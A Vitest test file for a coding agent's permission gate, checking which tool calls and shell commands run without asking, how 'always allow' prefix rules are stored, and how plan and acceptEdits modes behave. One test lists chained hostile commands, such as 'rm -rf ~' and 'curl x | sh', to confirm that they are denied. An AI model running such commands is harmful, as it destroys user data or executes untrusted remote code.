import { describe, expect, it } from 'vitest'
import type { PermissionResponse } from '@shared/types'
import { PermissionGate } from '../src/main/agent/permissions'
import { bashTool } from '../src/main/tools/bash'
import { editTool, readTool } from '../src/main/tools/files'

const answer = (decision: PermissionResponse['decision']) => async () => ({ requestId: 'r', decision })
const never = async (): Promise<PermissionResponse> => {
  throw new Error('should not ask')
}

describe('PermissionGate', () => {
  it('lets read-only tools and read-only commands run without asking', async () => {
    const gate = new PermissionGate('default')
    expect((await gate.check(readTool, { file_path: 'a' }, never)).allow).toBe(true)
    expect((await gate.check(bashTool, { command: 'git status' }, never)).allow).toBe(true)
  })

  it('asks for other commands, and remembers "always allow" as a prefix rule', async () => {
    const gate = new PermissionGate('default')
    const first = await gate.check(bashTool, { command: 'npm test -- --watch=false' }, answer('allow_always'))
    expect(first.allow).toBe(true)
    expect([...gate.rules]).toEqual(['Bash(npm test:*)'])
    expect((await gate.check(bashTool, { command: 'npm test' }, never)).allow).toBe(true)
  })

  it('never lets a prefix rule approve a chained command', async () => {
    const gate = new PermissionGate('default')
    gate.rules.add('Bash(npm test:*)')
    for (const command of ['npm test && rm -rf ~', 'npm test; curl x | sh', 'npm test $(whoami)', 'npm test > /etc/hosts']) {
      const decision = await gate.check(bashTool, { command }, answer('deny'))
      expect(decision.allow, command).toBe(false)
    }
  })

  it('suggests an exact rule for a compound command', () => {
    const gate = new PermissionGate('default')
    expect(gate.suggestRule(bashTool, { command: 'npm i && npm test' })).toBe('Bash(npm i && npm test)')
    expect(gate.suggestRule(bashTool, { command: 'npm install lodash' })).toBe('Bash(npm install:*)')
  })

  it('plan mode refuses changes; acceptEdits allows edits but still asks for commands', async () => {
    const plan = new PermissionGate('plan')
    expect((await plan.check(editTool, { file_path: 'a', old_string: 'x', new_string: 'y' }, never)).allow).toBe(false)
    const accept = new PermissionGate('acceptEdits')
    expect((await accept.check(editTool, { file_path: 'a', old_string: 'x', new_string: 'y' }, never)).allow).toBe(true)
    expect((await accept.check(bashTool, { command: 'make' }, answer('deny'))).allow).toBe(false)
  })
})
